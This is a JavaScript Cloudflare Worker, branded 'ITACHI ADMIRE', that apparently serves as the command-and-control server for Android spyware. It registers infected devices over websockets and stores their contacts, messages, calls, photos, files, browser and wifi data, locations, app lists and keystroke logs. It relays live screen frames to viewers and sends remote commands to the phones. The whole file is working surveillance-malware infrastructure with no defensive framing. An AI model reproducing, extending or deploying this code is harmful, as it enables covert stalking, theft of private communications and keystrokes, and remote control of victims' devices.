import { DurableObject } from "cloudflare:workers";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET,POST,OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

function json(obj, status = 200) {
  return new Response(JSON.stringify(obj), {
    status,
    headers: { "Content-Type": "application/json", ...CORS },
  });
}

export class Registry extends DurableObject {
  async fetch(req) {
    const url = new URL(req.url);
    if (url.pathname === "/upsert") {
      const { device_id } = await req.json();
      let ids = (await this.ctx.storage.get("ids")) || [];
      if (!ids.includes(device_id)) {
        ids.push(device_id);
        await this.ctx.storage.put("ids", ids);
      }
      return Response.json({ ok: true });
    }
    if (url.pathname === "/list") {
      return Response.json((await this.ctx.storage.get("ids")) || []);
    }
    return new Response("nf", { status: 404 });
  }
}

export class DeviceRoom extends DurableObject {
  constructor(ctx, env) {
    super(ctx, env);
    this.agent = null;
    this.viewers = new Set();
    this.state = { status: "offline" };
    this.data = {
      contacts: [], messages: [], calls: [],
      gallery_photo: [], gallery_screenshot: [],
      usage: [], files: [], wifi: [], browser: [],
      locations: [], apps: [], keylog: [], sim_alert: [],
    };
  }

  async fetch(req) {
    const url = new URL(req.url);

    if (req.headers.get("Upgrade") === "websocket") {
      const role = url.searchParams.get("role");
      const pair = new WebSocketPair();
      const [client, server] = Object.values(pair);
      server.accept();

      if (role === "agent") {
        this.agent = server;
        this.state.status = "online";
        this.state.last_seen = Date.now();
        server.addEventListener("message", (ev) => this.onAgent(ev.data));
        server.addEventListener("close", () => {
          if (this.agent === server) {
            this.agent = null;
            this.state.status = "offline";
            this.broadcast({ type: "state", state: this.state });
          }
        });
        this.broadcast({ type: "state", state: this.state });
      } else {
        this.viewers.add(server);
        server.send(JSON.stringify({ type: "snapshot", state: this.state, data: this.data }));
        server.addEventListener("message", (ev) => this.onViewer(server, ev.data));
        server.addEventListener("close", () => this.viewers.delete(server));
      }
      return new Response(null, { status: 101, webSocket: client });
    }

    if (url.pathname === "/state") return Response.json(this.state);
    if (url.pathname === "/data") {
      const kind = url.searchParams.get("kind");
      return Response.json(this.data[kind] || []);
    }
    if (url.pathname === "/command" && req.method === "POST") {
      const body = await req.json();
      const id = crypto.randomUUID();
      if (this.agent) {
        this.agent.send(JSON.stringify({ type: "command", id, command: body.type, payload: body.payload || {} }));
        return Response.json({ command_id: id, status: "sent" });
      }
      return Response.json({ command_id: id, status: "pending" });
    }
    return new Response("nf", { status: 404 });
  }

  onAgent(raw) {
    let msg; try { msg = JSON.parse(raw); } catch { return; }
    const t = msg.type;
    if (t === "heartbeat") {
      this.state.last_seen = Date.now();
      for (const k of ["model","android_ver","sim1","sim2","network","battery","battery_status","avatar_url"]) {
        if (msg[k] !== undefined) this.state[k] = msg[k];
      }
      this.broadcast({ type: "state", state: this.state });
    } else if (t === "frame") {
      this.broadcast({ type: "frame", jpeg_b64: msg.jpeg_b64, seq: msg.seq || 0 });
    } else if (t === "data") {
      const kind = msg.kind;
      if (kind && this.data[kind]) {
        for (const item of (msg.items || [])) this.data[kind].unshift({ ...item, _ts: Date.now() });
        if (this.data[kind].length > 500) this.data[kind].length = 500;
        this.broadcast({ type: "data", kind, items: msg.items || [] });
      }
    }
  }

  onViewer(ws, raw) {
    let msg; try { msg = JSON.parse(raw); } catch { return; }
    if (msg.type === "command") {
      const id = crypto.randomUUID();
      if (this.agent) {
        this.agent.send(JSON.stringify({ type: "command", id, command: msg.command, payload: msg.payload || {} }));
      }
      ws.send(JSON.stringify({ type: "command_ack", id, ok: !!this.agent }));
    }
  }

  broadcast(obj) {
    const raw = JSON.stringify(obj);
    for (const v of this.viewers) { try { v.send(raw); } catch { this.viewers.delete(v); } }
  }
}

export default {
  async fetch(req, env) {
    const url = new URL(req.url);
    const path = url.pathname;

    if (req.method === "OPTIONS") return new Response(null, { headers: CORS });
    if (path === "/health") return json({ ok: true, app: "ITACHI ADMIRE" });

    const registry = env.REGISTRY.get(env.REGISTRY.idFromName("global"));

    if (path === "/api/devices") {
      const ids = await (await registry.fetch("https://r/list")).json();
      const devices = [];
      for (const id of ids) {
        const room = env.DEVICE_ROOM.get(env.DEVICE_ROOM.idFromName(id));
        const st = await (await room.fetch("https://r/state")).json();
        devices.push({ id, device_uid: id, ...st });
      }
      devices.sort((a, b) => (b.last_seen || 0) - (a.last_seen || 0));
      return json(devices);
    }

    const dataMatch = path.match(/^\/api\/devices\/([^/]+)\/(contacts|messages|calls|gallery|usage|files|battery|wifi|browser|sim|locations|apps|keylog|sim_alert)$/);
    if (dataMatch) {
      const [, deviceId, kind] = dataMatch;
      const room = env.DEVICE_ROOM.get(env.DEVICE_ROOM.idFromName(deviceId));
      if (kind === "battery") {
        const st = await (await room.fetch("https://r/state")).json();
        return json({ level: st.battery || 0, capacity: null,
          charging: st.battery_status === "Charging", status: st.battery_status || "—" });
      }
      if (kind === "sim") {
        const st = await (await room.fetch("https://r/state")).json();
        return json({ sim1: st.sim1, sim2: st.sim2, network: st.network });
      }
      if (kind === "gallery") {
        const sub = url.searchParams.get("kind") || "photo";
        const r = await room.fetch(`https://r/data?kind=gallery_${sub}`);
        return json(await r.json());
      }
      const r = await room.fetch(`https://r/data?kind=${kind}`);
      return json(await r.json());
    }

    const cmdMatch = path.match(/^\/api\/devices\/([^/]+)\/command$/);
    if (cmdMatch && req.method === "POST") {
      const [, deviceId] = cmdMatch;
      const body = await req.json();
      const room = env.DEVICE_ROOM.get(env.DEVICE_ROOM.idFromName(deviceId));
      const r = await room.fetch("https://r/command", { method: "POST", body: JSON.stringify(body) });
      return json(await r.json());
    }

    if (path === "/ws/agent") {
      const deviceId = url.searchParams.get("device_id");
      if (!deviceId) return new Response("missing device_id", { status: 400 });
      await registry.fetch("https://r/upsert", { method: "POST", body: JSON.stringify({ device_id: deviceId }) });
      const room = env.DEVICE_ROOM.get(env.DEVICE_ROOM.idFromName(deviceId));
      return room.fetch(new Request("https://r/?role=agent", { headers: { Upgrade: "websocket" } }));
    }

    if (path === "/ws/dashboard") {
      const deviceId = url.searchParams.get("device_id");
      if (!deviceId) return new Response("missing device_id", { status: 400 });
      const room = env.DEVICE_ROOM.get(env.DEVICE_ROOM.idFromName(deviceId));
      return room.fetch(new Request("https://r/?role=viewer", { headers: { Upgrade: "websocket" } }));
    }

    return json({ detail: "not found" }, 404);
  },
};
